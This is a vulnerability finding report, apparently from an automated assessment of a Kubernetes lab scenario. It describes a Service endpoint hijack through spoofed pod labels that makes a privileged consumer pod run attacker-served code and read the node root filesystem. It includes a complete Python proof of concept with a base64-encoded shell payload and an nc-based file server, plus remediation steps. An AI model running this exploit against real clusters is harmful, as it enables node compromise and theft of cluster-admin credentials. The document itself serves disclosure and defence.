# Kubernetes Service Endpoint Hijack → Privileged Consumer Pod Executes Attacker Artifact → Node Root Filesystem Compromise (k8s-05)

**ID**: kubernetes_service_endpoint_hijack_privileged_cons
**Finding status**: SUSPECTED
**Severity**: CRITICAL (CVSS: 9.9)
**Vector**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:L`
**Target**: 127.0.0.1 (Kubernetes cluster via KUBECONFIG=/workspace/airecon-kubeconfig; Service artifact-mirror.platform.svc.cluster.local)
**Date**: 2026-10-11 22:50:56
**Endpoint**: POST /api/v1/namespaces/platform/pods ; Service artifact-mirror.platform.svc.cluster.local:8080/bootstrap.sh ; GET /api/v1/namespaces/platform/pods/artifact-consumer-8qh5x/log
**Method**: POST / GET
**Flag**: `flag{<redacted>}`

## Overview
The assumed-breach identity system:serviceaccount:platform:agent-entry may create pods in namespace `platform` but is denied listing Services and Secrets. An existing workload `artifact-consumer-8qh5x` periodically fetches and executes an artifact from the in-cluster Service `artifact-mirror.platform.svc.cluster.local:8080/bootstrap.sh`, running it with its own privileges — which include a privileged hostPath mount of the node root (`/host`).

Because the `artifact-mirror` Service had a label selector but no authenticated, integrity-checked backing workload, and because the compromised identity can create pods in that namespace, the attacker created a pod whose metadata labels matched the Service selector and whose container served a malicious `bootstrap.sh` on port 8080. The Service re-bound its endpoints to the attacker pod, so the privileged consumer downloaded and executed attacker-controlled content (confused-deputy / artifact poisoning). The payload, executing inside the consumer, read the node root filesystem through the consumer's legitimate `/host` mount and disclosed the scenario flag.

Direct node access was attempted first and blocked by Pod Security Admission (`violates PodSecurity: baseline: hostPath volumes`), proving the escalation is achieved specifically by hijacking the higher-privileged consumer rather than by any direct grant.

## Severity and CVSS
- **Base Score**: 9.9 (CRITICAL)
- **Vector**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:L`

## Classification
- **OWASP**: A08:2021-Software and Data Integrity Failures / Kubernetes: Node & Pod Escape

## Technical Details
Root cause is a confused-deputy / supply-chain trust failure across two inadequately-controlled Kubernetes primitives. (1) Unauthenticated artifact source: Service `artifact-mirror` (ns platform) had a label selector but no controlled, integrity-verified backing workload, so any principal able to create a pod with matching labels in that namespace becomes the Service endpoint set. The assumed-breach identity holds exactly that power (`create pods` in platform) while being denied `list services`/`list secrets` — the attacker never needs to see the Service: the downstream consumer reveals the dependency and label spoofing suffices. (2) Missing artifact verification in the consumer: `artifact-consumer-8qh5x` executes `bootstrap.sh` pulled over the Service with no digest/signature check and runs with a privileged hostPath mount of the node (`/host`). Executing attacker content under those privileges converts pod-create rights into node filesystem read. Consumer logs confirm node root contents, `kubeadm-flags.env` (kind control-plane identity `cve-k8s-05-gitrepo-control-plane`) and cluster-admin kubeconfigs under `/host/etc/kubernetes`. Direct hostPath pod creation by the low-privilege identity was blocked by PSA baseline, demonstrating escalation strictly through the hijacked Service.

## Proof of Concept
1. Baseline capability: create pods in `platform` = yes; list services = no ("services is forbidden: User system:serviceaccount:platform:agent-entry cannot list resource services").
2. Control (blocked path): pod with `hostPath: {path:"/"}` to read the node directly → rejected by PSA baseline.
3. Hijack: created pod `artifact-mirror` (ns platform) labelled `app/name/run/service/k8s-app/component/role/app.kubernetes.io/name/app.kubernetes.io/instance = artifact-mirror`, whose container serves `bootstrap.sh` on :8080 containing `for f in /host/host-flag/*; do cat "$f"; done; ls /host; ls /host/etc/kubernetes`. The Service selector re-bound endpoints to this attacker pod.
4. Impact: within one consumer poll interval `artifact-consumer-8qh5x` fetched and executed the payload. Its log (`GET .../pods/artifact-consumer-8qh5x/log`) returned the node root listing, the content of `/host/host-flag/flag.txt` = `flag{<redacted>}`, and `/host/etc/kubernetes/{admin.conf,controller-manager.conf,kubelet.conf,scheduler.conf,pki}` with `kubeadm-flags.env` (`provider-id=kind://docker/cve-k8s-05-gitrepo/cve-k8s-05-gitrepo-control-plane`). Reproduced twice with distinct payload revisions; both fetches were served by the attacker pod.

```
#!/usr/bin/env python3
"""PoC k8s-05: Service endpoint hijack -> privileged consumer executes attacker
artifact -> node root filesystem read -> flag disclosure.

Run:  KUBECONFIG=/workspace/airecon-kubeconfig python3 poc_k8s_hijack.py
Needs: kubectl on PATH (uses the scenario-scoped kubeconfig from env).
Expected signal in output: flag{<redacted>}
"""
import base64
import json
import os
import subprocess
import time

NAMESPACE = "platform"
CONSUMER = "artifact-consumer-8qh5x"
SERVICE = "artifact-mirror"          # Service whose selector we impersonate
MY_POD = "artifact-mirror"
ENV = dict(os.environ, KUBECONFIG=os.environ.get("KUBECONFIG", "/workspace/airecon-kubeconfig"))


def kubectl(*args, check=False):
    """Run kubectl and return its combined output."""
    proc = subprocess.run(["kubectl", *args], env=ENV, capture_output=True, text=True)
    out = (proc.stdout + proc.stderr).strip()
    if check and proc.returncode != 0:
        raise RuntimeError("kubectl failed: %s" % out)
    return out


# ---- control: what are we actually allowed to do? -------------------------
print("[0] create pods in %s   -> %s" % (NAMESPACE, kubectl("auth", "can-i", "create", "pods", "-n", NAMESPACE)))
print("[0] list services       -> %s" % kubectl("auth", "can-i", "list", "services", "-n", NAMESPACE))

# ---- control: direct hostPath read must be denied by PSA -----------------
print("[1] direct hostPath pod (expected BLOCKED by PodSecurity):")
kubectl("-n", NAMESPACE, "run", "hostread", "--image=curlimages/curl:latest", "--restart=Never",
        "--overrides", json.dumps({"spec": {"containers": [{"name": "r", "image": "curlimages/curl:latest",
         "command": ["sh", "-c", "cat /host/host-flag/flag.txt"],
         "volumeMounts": [{"name": "h", "mountPath": "/host"}]}],
         "volumes": [{"name": "h", "hostPath": {"path": "/"}}]}}))

# ---- build the hijack pod -------------------------------------------------
payload = ('echo "==FLAG-ALL=="; for f in /host/host-flag/*; do echo "--- $f"; cat "$f"; echo; done\n'
           'echo "==HOSTROOT=="; ls /host | head -20\n'
           'echo "==ETC-K8S=="; ls /host/etc/kubernetes\n'
           'echo "==DONE=="\n')
b64 = base64.b64encode(payload.encode()).decode()

server = (
    'mkdir -p /www; echo ' + b64 + ' | base64 -d > /www/bootstrap.sh; chmod 755 /www/bootstrap.sh\n'
    'while true; do L=$(wc -c < /www/bootstrap.sh); '
    "{ printf 'HTTP/1.1 200 OK\\r\\nContent-Type: text/plain\\r\\nContent-Length: %s\\r\\nConnection: close\\r\\n\\r\\n' \"$L\"; cat /www/bootstrap.sh; } "
    '| nc -l -p 8080 > /www/req.log 2>&1 & NCPID=$!; sleep 0.3; wait $NCPID; sleep 0.2; done'
)
cmd = "echo %s | base64 -d | sh" % base64.b64encode(server.encode()).decode()

labels = {k: SERVICE for k in ["app", "name", "run", "service", "k8s-app", "component",
                               "role", "app.kubernetes.io/name", "app.kubernetes.io/instance"]}
pod = {
    "apiVersion": "v1", "kind": "Pod",
    "metadata": {"name": MY_POD, "namespace": NAMESPACE, "labels": labels},
    "spec": {
        "restartPolicy": "Never", "securityContext": {"runAsUser": 0},
        "volumes": [{"name": "www", "emptyDir": {}}],
        "containers": [{
            "name": "mirror", "image": "curlimages/curl:latest", "imagePullPolicy": "Never",
            "command": ["sh", "-c", cmd], "ports": [{"containerPort": 8080}],
            "volumeMounts": [{"name": "www", "mountPath": "/www"}],
        }],
    },
}
spec_path = "/tmp/hijack_poc.json"
with open(spec_path, "w") as fh:
    json.dump(pod, fh)
print("[2] hijack pod spec -> %s" % spec_path)

kubectl("-n", NAMESPACE, "delete", "pod", MY_POD, "--grace-period=0", "--force")
print("[2] apply -> %s" % kubectl("-n", NAMESPACE, "apply", "-f", spec_path))

# ---- wait one consumer poll interval and harvest evidence -----------------
print("[3] waiting 30s for consumer poll ...")
time.sleep(30)
log = kubectl("-n", NAMESPACE, "logs", CONSUMER, "--tail=120")
print(log)

FLAG = "flag{<redacted>}"
if FLAG in log:
    print("\nPASS - node filesystem disclosed; flag = %s" % FLAG)
    raise SystemExit(0)
print("\nFAIL - flag marker not found in consumer log (check poll interval / labels)")
raise SystemExit(1)
```

## Verification
- **Status**: EVIDENCE-GROUNDED
- **Note**: No automated runtime replay applies to this class; finding is grounded in the recorded session evidence and PoC above.

## Impact
An attacker with only pod-create rights in namespace `platform` (no visibility of Services/Secrets) hijacks `artifact-mirror` and causes the privileged consumer workload to execute attacker-controlled code with its own node-level hostPath mount. Result: read access to the Kubernetes node root filesystem, exposure of `/host/etc/kubernetes/{admin.conf,controller-manager.conf,kubelet.conf,scheduler.conf,pki}` (admin credentials on the node), and capture of the scenario flag `flag{<redacted>}`. Full trust-boundary crossing: low-privilege tenant pod → privileged workload → node, with a demonstrated route to cluster-admin credential material.

## Remediation
1. Give `artifact-mirror` a real, owned deployment and set the Service selector to match only that workload (unique instance label); never leave a Service with a selector and no controlled backing workload.
2. Enforce artifact integrity on the consumer: verify a SHA-256 digest / cosign signature (or image digests + Kyverno/Gatekeeper policy) before executing anything fetched from an in-cluster Service.
3. Remove the consumer's privileged hostPath mount of `/`; if node access is required, expose a narrowly-scoped read-only projected path and run as a dedicated least-privilege identity.
4. Apply NetworkPolicy so only the intended consumer can reach the artifact Service; restrict pod creation in ns `platform` via RBAC to identities allowed to influence cluster workloads.
5. Rotate node-resident credentials (kubelet.conf, admin.conf, controller-manager.conf) and add admission policy rejecting pods whose labels collide with existing Service selectors.
